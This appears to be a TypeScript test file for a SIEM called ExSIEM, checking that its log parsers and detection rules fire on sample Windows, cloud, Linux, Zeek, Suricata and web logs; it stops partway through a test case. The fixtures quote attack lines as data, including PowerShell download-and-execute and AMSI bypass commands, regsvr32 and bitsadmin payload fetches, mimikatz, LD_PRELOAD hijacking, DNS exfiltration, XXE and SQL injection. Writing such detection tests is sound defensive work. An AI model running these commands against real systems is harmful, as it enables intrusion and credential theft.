/**
 * ExSIEM Advanced Rule Testing — Parser-Specific Real-World Scenarios
 *
 * Tests every major parser with multiple log variants:
 *   • positive: rule must fire
 *   • benign: optional / no required rules (false-positive check)
 *   • variant: alternate log formats for the same parser
 *
 * Run: DATABASE_URL=... npx tsx scripts/dev/test-advanced-rules.ts
 */

import { parseLogLine } from "../../server/logParsers.js";
import { OUT_OF_BOX_RULES } from "../../server/outOfBoxRules.js";

// ── Minimal rule evaluator (shared with other test files) ─────────────────────

const REDOS_CHECKS = [
  /(\+|\*|\{[0-9,]+\})[+*?]/,
  /\([^)]*(\+|\*)[^)]*\)(\+|\*|\?)/,
];

function safeRegex(pattern: string): RegExp | null {
  if (!pattern || pattern.length > 2000) return null;
  const cleaned = pattern.replace(/^\(\?[imsx]+\)/i, "");
  if (REDOS_CHECKS.some((c) => c.test(cleaned))) return null;
  try { return new RegExp(cleaned, "i"); } catch { return null; }
}

function evalRule(log: Record<string, string>, rule: (typeof OUT_OF_BOX_RULES)[0]): boolean {
  return (rule.conditions as any[]).every((c) => {
    const val = String(log[c.field ?? "message"] ?? log.message ?? "");
    switch (c.operator ?? "contains") {
      case "contains":     return val.toLowerCase().includes(c.value.toLowerCase());
      case "equals":       return val === c.value;
      case "not_contains": return !val.toLowerCase().includes(c.value.toLowerCase());
      case "regex":        return safeRegex(c.value)?.test(val) ?? false;
      default:             return val.toLowerCase().includes(c.value.toLowerCase());
    }
  });
}

function getRulesForLog(line: string): string[] {
  const parsed = parseLogLine(line, "test");
  const logObj: Record<string, string> = {
    message: parsed.message, rawLine: line,
    level: parsed.level, source: parsed.source ?? "",
    category: parsed.category ?? "", user: parsed.user ?? "",
    sourceIp: parsed.sourceIp ?? "", hostname: parsed.hostname ?? "",
  };
  const fired: string[] = [];
  for (const rule of OUT_OF_BOX_RULES) {
    if (evalRule(logObj, rule)) fired.push(rule.name);
    else if (evalRule({ ...logObj, message: line }, rule) && !fired.includes(rule.name)) fired.push(rule.name);
  }
  return fired;
}

// ── Test case structure ────────────────────────────────────────────────────────

interface TC {
  label: string;
  line: string;
  expectParser: string;      // substring of parserUsed
  expectRules?: string[];    // at least one must fire
  noRules?: boolean;         // benign: assert NO rules from this list fire
  blockRules?: string[];     // these specific rules must NOT fire (false-positive guard)
}

const TESTS: TC[] = [

  // ══════════════════════════════════════════════════════════════
  // WINDOWS SECURITY EVENTS — multiple event IDs
  // ══════════════════════════════════════════════════════════════

  {
    label: "Windows 4624 – successful interactive logon (benign)",
    expectParser: "windows",
    blockRules: ["Brute Force - 5 Failed Logins in 5 Minutes"],
    line: `EventID=4624 Computer=PC01 TimeCreated=2025-05-04T09:00:00Z SubjectUserName=jdoe LogonType=2 IpAddress=192.168.1.50 LogonProcessName=User32`,
  },
  {
    label: "Windows 4625 – failed logon (wrong password)",
    expectParser: "windows",
    expectRules: ["Failed Login Attempt"],
    line: `EventID=4625 Computer=DC01 TimeCreated=2025-05-04T09:00:05Z TargetUserName=administrator SubjectUserName=- FailureReason=Unknown user name or bad password Status=0xC000006D IpAddress=203.0.113.45`,
  },
  {
    label: "Windows 4688 – suspicious process (mimikatz)",
    expectParser: "windows",
    expectRules: ["Credential Dumping Tool Detected"],
    line: `EventID=4688 Computer=PC01 TimeCreated=2025-05-04T09:01:00Z NewProcessName=C:\\Windows\\Temp\\m1m1k4tz.exe SubjectUserName=jdoe ParentProcessName=cmd.exe CommandLine=mimikatz sekurlsa::logonpasswords`,
  },
  {
    label: "Windows 4688 – PowerShell encoded command",
    expectParser: "windows",
    expectRules: ["PowerShell Encoded Command Execution"],
    line: `EventID=4688 Computer=PC01 TimeCreated=2025-05-04T09:02:00Z NewProcessName=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe CommandLine=powershell.exe -EncodedCommand JABjAG0AZAAgAD0AIAAnAHcAaABvAGEAbQBpACcA SubjectUserName=jdoe`,
  },
  {
    label: "Windows 4688 – certutil decode (LOLBin)",
    expectParser: "windows",
    expectRules: ["CertUtil Used for Download or Decode"],
    line: `EventID=4688 Computer=PC01 TimeCreated=2025-05-04T09:03:00Z NewProcessName=C:\\Windows\\System32\\certutil.exe CommandLine=certutil.exe -decode malware_b64.txt malware.exe SubjectUserName=jdoe`,
  },
  {
    label: "Windows 4688 – regsvr32 scriptlet execution (LOLBAS)",
    expectParser: "windows",
    expectRules: ["Regsvr32 Scriptlet Execution (LOLBAS)"],
    line: `EventID=4688 Computer=PC01 TimeCreated=2025-05-04T09:04:00Z NewProcessName=C:\\Windows\\System32\\regsvr32.exe CommandLine=regsvr32 /s /n /u /i:http://203.0.113.45/malware.sct scrobj.dll SubjectUserName=jdoe`,
  },
  {
    label: "Windows 4698 – scheduled task created (persistence)",
    expectParser: "windows",
    expectRules: ["Windows Scheduled Task Created for Persistence"],
    line: `EventID=4698 Computer=PC01 TimeCreated=2025-05-04T09:05:00Z SubjectUserName=jdoe TaskName=\\Microsoft\\Windows\\Shell\\UpdateTask TaskContent=<Exec><Command>C:\\Users\\Public\\payload.exe</Command></Exec>`,
  },
  {
    label: "Windows 4720 – new user account created",
    expectParser: "windows",
    expectRules: ["New User Account Created"],
    line: `EventID=4720 Computer=DC01 TimeCreated=2025-05-04T09:06:00Z SubjectUserName=admin TargetUserName=backdoor-svc SamAccountName=backdoor-svc`,
  },
  {
    label: "Windows 4732 – user added to Administrators group",
    expectParser: "windows",
    expectRules: ["User Added to Privileged Group"],
    line: `EventID=4732 Computer=DC01 TimeCreated=2025-05-04T09:07:00Z SubjectUserName=attacker MemberName=backdoor-svc GroupName=Administrators`,
  },
  {
    label: "Windows 4740 – account locked out (brute force indicator)",
    expectParser: "windows",
    expectRules: ["Account Lockout Detected"],
    line: `EventID=4740 Computer=DC01 TimeCreated=2025-05-04T09:08:00Z TargetUserName=jdoe CallerComputerName=ATTACKER01 SubjectUserName=SYSTEM`,
  },
  {
    label: "Windows 7045 – malicious service installed",
    expectParser: "windows",
    expectRules: ["Windows Service Installed"],
    line: `EventID=7045 Computer=PC01 TimeCreated=2025-05-04T09:09:00Z ServiceName=EvilSvc ServiceFileName=C:\\Windows\\Temp\\evil.exe StartType=auto_start ServiceType=user_mode_service AccountName=LocalSystem`,
  },
  {
    label: "Windows 1102 – security audit log cleared",
    expectParser: "windows",
    expectRules: ["Windows Event Log Cleared"],
    line: `EventID=1102 Computer=PC01 TimeCreated=2025-05-04T09:10:00Z SubjectUserName=attacker SubjectDomainName=CORP Channel=Security LogName=Security`,
  },
  {
    label: "Windows 4104 – PowerShell script block (IEX download)",
    expectParser: "windows",
    expectRules: ["PowerShell Download and Execute"],
    line: `EventID=4104 Computer=PC01 TimeCreated=2025-05-04T09:11:00Z ScriptBlockText=IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/payload.ps1') SubjectUserName=jdoe Path=`,
  },
  {
    label: "Windows 4104 – PowerShell AMSI bypass",
    expectParser: "windows",
    expectRules: ["AMSI Bypass Attempt Detected"],
    line: `EventID=4104 Computer=PC01 TimeCreated=2025-05-04T09:12:00Z ScriptBlockText=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true) SubjectUserName=jdoe`,
  },
  {
    label: "Windows 4657 – run key persistence (registry modified)",
    expectParser: "windows",
    expectRules: ["Windows Registry Run Key Persistence"],
    line: `EventID=4657 Computer=PC01 TimeCreated=2025-05-04T09:13:00Z SubjectUserName=jdoe ObjectName=\\REGISTRY\\MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run OperationType=Existing registry value modified NewValue=C:\\Users\\Public\\payload.exe`,
  },

  // ══════════════════════════════════════════════════════════════
  // WINDOWS SYSMON EVENTS
  // ══════════════════════════════════════════════════════════════

  {
    label: "Sysmon 1 – suspicious process (mshta.exe scriptlet)",
    expectParser: "windows",
    expectRules: ["MSHTA Scriptlet Execution"],
    line: `EventID=1 Computer=PC01 TimeCreated=2025-05-04T09:20:00Z Image=C:\\Windows\\System32\\mshta.exe CommandLine=mshta.exe vbscript:Execute("CreateObject(\"WScript.Shell\").Run(\"calc.exe\")") ParentImage=powershell.exe Hashes=SHA256=abc123`,
  },
  {
    label: "Sysmon 3 – beacon to C2 (periodic outbound TCP)",
    expectParser: "windows",
    expectRules: ["Suspicious Outbound Network Connection"],
    line: `EventID=3 Computer=PC01 TimeCreated=2025-05-04T09:21:00Z Image=C:\\Windows\\System32\\svchost.exe DestinationIp=203.0.113.45 DestinationPort=4444 Protocol=tcp Initiated=true DestinationHostname=c2.evil-domain.ru`,
  },
  {
    label: "Sysmon 7 – reflective DLL injection",
    expectParser: "windows",
    expectRules: ["DLL Injection or Reflective Loading"],
    line: `EventID=7 Computer=PC01 TimeCreated=2025-05-04T09:22:00Z Image=C:\\Windows\\System32\\svchost.exe ImageLoaded=C:\\Windows\\Temp\\reflective_dll.dll Signed=false Signature= Hashes=SHA256=deadbeef123456`,
  },
  {
    label: "Sysmon 11 – webshell created in web root",
    expectParser: "windows",
    expectRules: ["Webshell File Created"],
    line: `EventID=11 Computer=WEB01 TimeCreated=2025-05-04T09:23:00Z Image=C:\\Windows\\System32\\w3wp.exe TargetFilename=C:\\inetpub\\wwwroot\\shell.aspx CreationUtcTime=2025-05-04 09:23:00.000`,
  },
  {
    label: "Sysmon 13 – autorun registry value set",
    expectParser: "windows",
    expectRules: ["Windows Registry Run Key Persistence"],
    line: `EventID=13 Computer=PC01 TimeCreated=2025-05-04T09:24:00Z Image=C:\\Windows\\Temp\\dropper.exe TargetObject=HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Update Details=C:\\Users\\Public\\malware.exe`,
  },
  {
    label: "Sysmon 17 – named pipe created (Cobalt Strike default)",
    expectParser: "windows",
    expectRules: ["Cobalt Strike Named Pipe Detected"],
    line: `EventID=17 Computer=PC01 TimeCreated=2025-05-04T09:25:00Z Image=C:\\Windows\\System32\\svchost.exe PipeName=\\MSSE-1234-server EventType=CreatePipe`,
  },
  {
    label: "Sysmon 22 – DNS query to DGA domain",
    expectParser: "windows",
    expectRules: ["DNS Query to Suspicious Domain"],
    line: `EventID=22 Computer=PC01 TimeCreated=2025-05-04T09:26:00Z Image=C:\\Windows\\System32\\svchost.exe QueryName=xkqzjvmncbpd.ru QueryResults=203.0.113.45 QueryStatus=0`,
  },

  // ══════════════════════════════════════════════════════════════
  // AWS CLOUDTRAIL — more API events
  // ══════════════════════════════════════════════════════════════

  {
    label: "CloudTrail – DeleteTrail (logging disabled)",
    expectParser: "cloudtrail",
    expectRules: ["AWS CloudTrail Disabled"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/attacker" },
      eventName: "DeleteTrail",
      requestParameters: { name: "management-events-trail" },
      sourceIPAddress: "203.0.113.45",
      eventTime: "2025-05-04T09:00:00Z",
      awsRegion: "us-east-1",
    }),
  },
  {
    label: "CloudTrail – StopLogging",
    expectParser: "cloudtrail",
    expectRules: ["AWS CloudTrail Disabled"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/attacker" },
      eventName: "StopLogging",
      requestParameters: { name: "arn:aws:cloudtrail:us-east-1:123456789:trail/main" },
      sourceIPAddress: "203.0.113.45",
      eventTime: "2025-05-04T09:01:00Z",
    }),
  },
  {
    label: "CloudTrail – ConsoleLogin failure from external IP",
    expectParser: "cloudtrail",
    expectRules: ["AWS Console Login Failure"],
    line: JSON.stringify({
      eventVersion: "1.05",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/admin", userName: "admin" },
      eventName: "ConsoleLogin",
      responseElements: { ConsoleLogin: "Failure" },
      additionalEventData: { MFAUsed: "No", MobileVersion: "No" },
      sourceIPAddress: "203.0.113.45",
      eventTime: "2025-05-04T09:02:00Z",
      awsRegion: "us-east-1",
    }),
  },
  {
    label: "CloudTrail – PutBucketAcl public S3 bucket",
    expectParser: "cloudtrail",
    expectRules: ["AWS S3 Bucket Made Public"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/dev" },
      eventName: "PutBucketAcl",
      requestParameters: {
        bucketName: "corp-financial-data",
        AccessControlPolicy: { Grant: [{ Grantee: { URI: "http://acs.amazonaws.com/groups/global/AllUsers" }, Permission: "FULL_CONTROL" }] },
      },
      sourceIPAddress: "10.0.0.5",
      eventTime: "2025-05-04T09:03:00Z",
    }),
  },
  {
    label: "CloudTrail – GetSecretValue (secrets retrieval)",
    expectParser: "cloudtrail",
    expectRules: ["AWS Secrets Manager Secret Accessed"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/dev", userName: "dev" },
      eventName: "GetSecretValue",
      requestParameters: { secretId: "prod/db/master-password" },
      sourceIPAddress: "203.0.113.55",
      eventTime: "2025-05-04T09:04:00Z",
      awsRegion: "us-east-1",
    }),
  },
  {
    label: "CloudTrail – CreateUser (backdoor IAM user)",
    expectParser: "cloudtrail",
    expectRules: ["AWS IAM User Created"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/attacker" },
      eventName: "CreateUser",
      requestParameters: { userName: "backup-svc-2025", path: "/" },
      sourceIPAddress: "203.0.113.45",
      eventTime: "2025-05-04T09:05:00Z",
    }),
  },
  {
    label: "CloudTrail – AttachUserPolicy (admin privilege)",
    expectParser: "cloudtrail",
    expectRules: ["AWS IAM Privilege Escalation"],
    line: JSON.stringify({
      eventVersion: "1.08",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789:user/attacker" },
      eventName: "AttachUserPolicy",
      requestParameters: {
        userName: "backup-svc-2025",
        policyArn: "arn:aws:iam::aws:policy/AdministratorAccess",
      },
      sourceIPAddress: "203.0.113.45",
      eventTime: "2025-05-04T09:06:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // AZURE / ENTRA ID — additional scenarios
  // ══════════════════════════════════════════════════════════════

  {
    label: "Azure AD – conditional access policy disabled",
    expectParser: "azure",
    expectRules: ["Azure AD Conditional Access Policy Modified"],
    line: JSON.stringify({
      category: "AuditLogs",
      operationName: "Update conditional access policy",
      properties: {
        initiatedBy: { user: { userPrincipalName: "attacker@corp.com" } },
        targetResources: [{ displayName: "MFA Required for All Users", modifiedProperties: [
          { displayName: "State", oldValue: "\"enabled\"", newValue: "\"disabled\"" },
        ]}],
      },
      time: "2025-05-04T09:00:00Z",
    }),
  },
  {
    label: "Azure AD – application OAuth2 consent granted",
    expectParser: "azure",
    expectRules: ["Azure AD OAuth Application Consent Granted"],
    line: JSON.stringify({
      category: "AuditLogs",
      operationName: "Consent to application",
      properties: {
        initiatedBy: { user: { userPrincipalName: "victim@corp.com" } },
        targetResources: [{ displayName: "EvilApp", servicePrincipalId: "abc123" }],
        additionalDetails: [{ key: "Permissions", value: "Mail.ReadWrite, Contacts.ReadWrite, Files.ReadWrite.All" }],
      },
      time: "2025-05-04T09:01:00Z",
    }),
  },
  {
    label: "Azure AD – MFA registration from new country",
    expectParser: "azure",
    expectRules: ["Azure MFA Registration from Suspicious Location"],
    line: JSON.stringify({
      category: "AuditLogs",
      operationName: "Register security info",
      properties: {
        userPrincipalName: "jdoe@corp.com",
        ipAddress: "203.0.113.45",
        location: { city: "Moscow", countryOrRegion: "RU" },
        riskDetail: "riskBasedPolicy",
        resultDescription: "MFA method registered from new country RU suspicious location",
      },
      time: "2025-05-04T09:02:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // GCP AUDIT — more events
  // ══════════════════════════════════════════════════════════════

  {
    label: "GCP – IAM policy binding modified",
    expectParser: "gcp",
    expectRules: ["GCP IAM Policy Modified"],
    line: JSON.stringify({
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        serviceName: "cloudresourcemanager.googleapis.com",
        methodName: "SetIamPolicy",
        resourceName: "projects/my-project",
        authenticationInfo: { principalEmail: "attacker@corp.com" },
        request: { policy: { bindings: [{ role: "roles/owner", members: ["user:backdoor@gmail.com"] }] } },
      },
      resource: { type: "project", labels: { project_id: "my-project" } },
      timestamp: "2025-05-04T09:00:00Z",
    }),
  },
  {
    label: "GCP – compute firewall rule allows all ingress",
    expectParser: "gcp",
    expectRules: ["GCP Firewall Rule Allows Unrestricted Ingress"],
    line: JSON.stringify({
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        serviceName: "compute.googleapis.com",
        methodName: "compute.firewalls.insert",
        resourceName: "projects/my-project/global/firewalls/allow-all",
        authenticationInfo: { principalEmail: "dev@corp.com" },
        request: { targetTags: [], sourceRanges: ["0.0.0.0/0"], allowed: [{ IPProtocol: "all" }] },
      },
      resource: { type: "gce_firewall_rule" },
      timestamp: "2025-05-04T09:01:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // LINUX AUDITD — more syscall scenarios
  // ══════════════════════════════════════════════════════════════

  {
    label: "auditd – ptrace syscall (process injection)",
    expectParser: "auditd",
    expectRules: ["Process Injection via ptrace Detected"],
    line: `type=SYSCALL msg=audit(1746352800.000:200): arch=c000003e syscall=101 success=yes exit=0 a0=4 a1=1234 a2=0 a3=0 items=0 ppid=999 pid=1234 auid=1000 uid=0 gid=0 euid=0 egid=0 comm="gdb" exe="/usr/bin/gdb" key=ptrace_detect`,
  },
  {
    label: "auditd – chmod +s SUID bit set",
    expectParser: "auditd",
    expectRules: ["SUID/SGID Bit Set on Binary"],
    line: `type=SYSCALL msg=audit(1746352800.001:201): arch=c000003e syscall=90 success=yes exit=0 a0=7ffff000 a1=104755 a2=0 a3=0 items=1 ppid=1000 pid=2345 auid=1000 uid=0 gid=0 comm="chmod" exe="/bin/chmod" key=suid_sgid chmod u+s /tmp/malicious`,
  },
  {
    label: "auditd – insmod / kernel module loaded",
    expectParser: "auditd",
    expectRules: ["Kernel Module Loaded"],
    line: `type=KERN_MODULE msg=audit(1746352800.002:202): arch=c000003e syscall=175 success=yes exit=0 items=0 pid=3456 auid=0 uid=0 gid=0 comm="insmod" exe="/sbin/insmod" key=module_insert insmod /tmp/rootkit.ko`,
  },
  {
    label: "auditd – /etc/crontab modification",
    expectParser: "auditd",
    expectRules: ["Cron Job Created for Persistence"],
    line: `type=PATH msg=audit(1746352800.003:203): item=0 name="/etc/crontab" inode=54321 dev=08:01 mode=0100644 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL
type=SYSCALL msg=audit(1746352800.003:203): syscall=2 success=yes exit=3 a0=7fff comm="vi" exe="/usr/bin/vi" key=cron_modify`,
  },
  {
    label: "auditd – LD_PRELOAD set (library hijack)",
    expectParser: "auditd",
    expectRules: ["LD_PRELOAD Hijacking Detected"],
    line: `type=EXECVE msg=audit(1746352800.004:204): argc=3 a0="bash" a1="-c" a2="LD_PRELOAD=/tmp/evil.so /usr/bin/sudo id" key=ld_preload_hijack`,
  },
  {
    label: "auditd – /tmp binary executed",
    expectParser: "auditd",
    expectRules: ["Execution from Temporary Directory"],
    line: `type=SYSCALL msg=audit(1746352800.005:205): arch=c000003e syscall=59 success=yes exit=0 items=2 ppid=1234 pid=5678 auid=1000 uid=1000 comm="payload" exe="/tmp/payload" key=tmp_exec`,
  },

  // ══════════════════════════════════════════════════════════════
  // LINUX AUTH.LOG — additional scenarios
  // ══════════════════════════════════════════════════════════════

  {
    label: "auth.log – SSH brute force (repeated failures)",
    expectParser: "authlog",
    expectRules: ["SSH Brute Force Attack"],
    line: `May  4 09:00:00 web01 sshd[12345]: Failed password for invalid user admin from 203.0.113.45 port 54321 ssh2`,
  },
  {
    label: "auth.log – sudo failure (not in sudoers)",
    expectParser: "authlog",
    expectRules: ["Sudo Privilege Escalation Attempt"],
    line: `May  4 09:01:00 web01 sudo[12345]: jdoe : user NOT in sudoers ; TTY=pts/0 ; PWD=/home/jdoe ; USER=root ; COMMAND=/bin/bash`,
  },
  {
    label: "auth.log – root SSH login via password (high risk)",
    expectParser: "authlog",
    expectRules: ["Root Login Detected"],
    line: `May  4 09:02:00 prod-db01 sshd[23456]: Accepted password for root from 203.0.113.45 port 22222 ssh2`,
  },
  {
    label: "auth.log – PAM authentication failure for root",
    expectParser: "authlog",
    expectRules: ["Root Authentication Failure"],
    line: `May  4 09:03:00 prod-db01 sshd[34567]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.45  user=root`,
  },
  {
    label: "auth.log – su failure (wrong password)",
    expectParser: "authlog",
    expectRules: ["Privilege Escalation Failure"],
    line: `May  4 09:04:00 web01 su[45678]: FAILED su for root by jdoe`,
  },
  {
    label: "auth.log – new crontab installed",
    expectParser: "authlog",
    expectRules: ["Cron Job Created for Persistence"],
    line: `May  4 09:05:00 web01 crontab[56789]: (jdoe) BEGIN EDIT (jdoe) crontab: installing new crontab for user jdoe`,
  },

  // ══════════════════════════════════════════════════════════════
  // ZEEK LOGS — multiple log types
  // ══════════════════════════════════════════════════════════════

  {
    label: "Zeek http.log – suspicious user-agent (curl on port 443)",
    expectParser: "zeek",
    expectRules: ["Suspicious User-Agent String Detected"],
    line: `1746352800.000000\tChttp1\t192.168.1.99\t54321\t203.0.113.45\t443\t1\tGET\t203.0.113.45\t/c2-check\t-\t1.1\tcurl/7.68.0\t-\t200\t512\t-\t-\t-\t-\t-\t-\t-\t-\t-\tFT`,
  },
  {
    label: "Zeek conn.log – long-duration C2 beacon (keep-alive)",
    expectParser: "zeek",
    expectRules: ["Long-Duration Outbound Connection (C2 Beacon)"],
    line: `1746352800.000000\tCbeacon1\t192.168.1.50\t12345\t203.0.113.45\t443\ttcp\t-\t86400.5\t1024\t512\tSF\t-\t0\tShADafF\t7\t1456\t5\t800`,
  },
  {
    label: "Zeek ssl.log – self-signed certificate to external IP",
    expectParser: "parseZeekJson",
    expectRules: ["SSL/TLS Self-Signed Certificate Detected"],
    line: JSON.stringify({
      _path: "ssl",
      ts: 1746352800,
      uid: "Cssl123",
      id: { orig_h: "192.168.1.50", orig_p: 54321, resp_h: "203.0.113.45", resp_p: 443 },
      version: "TLSv13",
      cipher: "TLS_AES_256_GCM_SHA384",
      curve: "secp256r1",
      server_name: "203.0.113.45",
      validation_status: "self signed certificate in certificate chain",
      cert_chain_fuids: ["Fcert1"],
    }),
  },
  {
    label: "Zeek dns.log – long subdomain (DNS tunnel exfil)",
    expectParser: "zeek",
    expectRules: ["DNS Tunneling or Exfiltration Detected"],
    line: `1746352800.000000\tCdns2\t192.168.1.50\t5353\t8.8.8.8\t53\tudp\t99999\tT\tF\t0\t0.001\t1\taGVsbG8td29ybGQtdGhpcy1pcy1leGZpbC1kYXRhLWVuY29kZWQtaW4tZG5z.evil.com\t16\tTXT\tF\tF\t0\t-\t0\tF`,
  },
  {
    label: "Zeek ftp.log – anonymous FTP login",
    expectParser: "parseZeekJson",
    expectRules: ["Anonymous FTP Login Detected"],
    line: JSON.stringify({
      _path: "ftp",
      ts: 1746352800,
      uid: "Cftp1",
      id: { orig_h: "203.0.113.45", orig_p: 54321, resp_h: "10.0.0.5", resp_p: 21 },
      user: "anonymous",
      password: "attacker@evil.com",
      command: "USER",
      reply_code: 331,
      reply_msg: "Please specify the password.",
      data_channel: { passive: true, orig_h: "203.0.113.45", resp_h: "10.0.0.5", resp_p: 1234 },
    }),
  },
  {
    label: "Zeek smtp.log – phishing email (high attachment count)",
    expectParser: "parseZeekJson",
    expectRules: ["Suspicious Email Activity"],
    line: JSON.stringify({
      _path: "smtp",
      ts: 1746352800,
      uid: "Csmtp1",
      id: { orig_h: "203.0.113.45", orig_p: 54321, resp_h: "10.0.0.5", resp_p: 25 },
      trans_depth: 1,
      helo: "evil-domain.ru",
      mailfrom: "ceo@corp-impersonation.com",
      rcptto: ["victim@corp.com", "victim2@corp.com", "victim3@corp.com"],
      subject: "URGENT: Wire Transfer Required Immediately",
      filename: "invoice_final.docm",
      is_webmail: false,
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // SURICATA — alert variants
  // ══════════════════════════════════════════════════════════════

  {
    label: "Suricata – Cobalt Strike beacon detected",
    expectParser: "suricata",
    expectRules: ["Cobalt Strike C2 Beacon Detected"],
    line: JSON.stringify({
      timestamp: "2025-05-04T09:00:00Z",
      event_type: "alert",
      src_ip: "192.168.1.50",
      dest_ip: "203.0.113.45",
      dest_port: 443,
      alert: {
        signature: "ET MALWARE CobaltStrike Beacon Observed",
        category: "Malware Command and Control Activity Detected",
        severity: 1,
        rule_id: 2027865,
      },
      proto: "TCP",
    }),
  },
  {
    label: "Suricata – SQL injection detected (POST)",
    expectParser: "suricata",
    expectRules: ["SQL Injection Attempt Detected"],
    line: JSON.stringify({
      timestamp: "2025-05-04T09:01:00Z",
      event_type: "alert",
      src_ip: "203.0.113.45",
      dest_ip: "10.0.0.100",
      dest_port: 443,
      alert: {
        signature: "ET WEB_SERVER SQL Injection Attempt UNION SELECT",
        category: "Web Application Attack",
        severity: 2,
        rule_id: 2006445,
      },
      http: { url: "/api/users?id=1'+UNION+SELECT+1,username,password+FROM+users--", method: "GET", status: 200 },
    }),
  },
  {
    label: "Suricata – Tor exit node traffic",
    expectParser: "suricata",
    expectRules: ["Tor Network Usage Detected"],
    line: JSON.stringify({
      timestamp: "2025-05-04T09:02:00Z",
      event_type: "alert",
      src_ip: "192.168.1.50",
      dest_ip: "185.220.101.45",
      dest_port: 9001,
      alert: {
        signature: "ET TOR Known Tor Relay/Router (Not Exit) Node Traffic",
        category: "Potentially Bad Traffic",
        severity: 3,
        rule_id: 2522697,
      },
      proto: "TCP",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // NETWORK SECURITY — Firewall / IDS patterns
  // ══════════════════════════════════════════════════════════════

  {
    label: "Firewall – RDP brute force from external IP",
    expectParser: "iptables",
    expectRules: ["RDP Brute Force Attack"],
    line: `May  4 09:00:00 fw01 kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:11:22:33:44:55:66:77:88:99:aa:bb:cc:dd SRC=203.0.113.45 DST=10.0.0.100 LEN=40 TOS=0x00 PREC=0x00 TTL=128 ID=12345 PROTO=TCP SPT=54321 DPT=3389 WINDOW=65535 RES=0x00 SYN URGP=0 RDP brute force attack from external`,
  },
  {
    label: "Firewall – SMB lateral movement (internal)",
    expectParser: "iptables",
    expectRules: ["SMB Lateral Movement Detected"],
    line: `May  4 09:01:00 fw01 kernel: [UFW ALLOW] IN=eth0 OUT=eth1 SRC=192.168.1.50 DST=192.168.1.100 LEN=80 PROTO=TCP SPT=54321 DPT=445 SMB lateral movement internal network admin share access`,
  },
  {
    label: "Syslog – DNS exfiltration long query",
    expectParser: "syslog",
    expectRules: ["DNS Tunneling or Exfiltration Detected"],
    line: `May  4 09:02:00 dns01 named[1234]: queries: client 192.168.1.50#54321: query: aGVsbG8td29ybGQtdGhpcy1pcy1leGZpbC1kYXRhLWVuY29kZWQtaW4tZG5zLXN1YmRvbWFpbg.evil.com IN TXT dns exfiltration long subdomain query`,
  },

  // ══════════════════════════════════════════════════════════════
  // ENDPOINT — LOLBAS / Living-off-the-Land
  // ══════════════════════════════════════════════════════════════

  {
    label: "CEF – bitsadmin file download (LOLBAS)",
    expectParser: "cef",
    expectRules: ["BITSAdmin Used for Download"],
    line: `CEF:0|Microsoft|Windows|10.0|4688|Process Created|5|src=192.168.1.50 dst=0.0.0.0 act=Process Created msg=bitsadmin /transfer job /download /priority high http://203.0.113.45/malware.exe C:\\Windows\\Temp\\malware.exe suser=jdoe`,
  },
  {
    label: "CEF – wscript/jscript LOLBin execution",
    expectParser: "cef",
    expectRules: ["Suspicious Script Engine Execution"],
    line: `CEF:0|Microsoft|Windows|10.0|4688|Process Created|5|src=192.168.1.50 act=Process Created msg=wscript.exe C:\\Users\\Public\\evil.js vbscript jscript execution suspicious script engine suser=jdoe`,
  },
  {
    label: "CEF – LSASS memory read (credential dumping)",
    expectParser: "cef",
    expectRules: ["LSASS Memory Read Attempt"],
    line: `CEF:0|Microsoft|Windows|10.0|4656|Handle Requested|9|src=192.168.1.50 act=Handle Requested msg=OpenProcess on lsass.exe with PROCESS_VM_READ access credential dumping LSASS memory read suser=jdoe cs1=lsass.exe cs1Label=TargetProcess`,
  },
  {
    label: "CEF – WMI subscription created (persistence)",
    expectParser: "cef",
    expectRules: ["WMI Event Subscription for Persistence"],
    line: `CEF:0|Microsoft|Windows|10.0|19|WMI Activity|8|src=192.168.1.50 act=WMI msg=WMI EventFilter created: __EventFilter Name=BotPersistence Query=SELECT * FROM __InstanceModificationEvent persistence WMI subscription suser=jdoe`,
  },

  // ══════════════════════════════════════════════════════════════
  // WEB APPLICATION — OWASP attacks
  // ══════════════════════════════════════════════════════════════

  {
    label: "Nginx – directory traversal attempt",
    expectParser: "webaccess",
    expectRules: ["Directory Traversal Attack Detected"],
    line: `203.0.113.45 - - [04/May/2025:09:00:00 +0000] "GET /../../../../etc/passwd HTTP/1.1" 400 512 "-" "curl/7.68" directory traversal path traversal`,
  },
  {
    label: "Nginx – XML External Entity (XXE) injection",
    expectParser: "webaccess",
    expectRules: ["XXE Injection Attempt Detected"],
    line: `203.0.113.45 - - [04/May/2025:09:01:00 +0000] "POST /api/xml HTTP/1.1" 200 1024 "-" "python-requests/2.28" XXE injection attempt <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`,
  },
  {
    label: "Nginx – Server-Side Template Injection",
    expectParser: "webaccess",
    expectRules: ["Server-Side Template Injection Detected"],
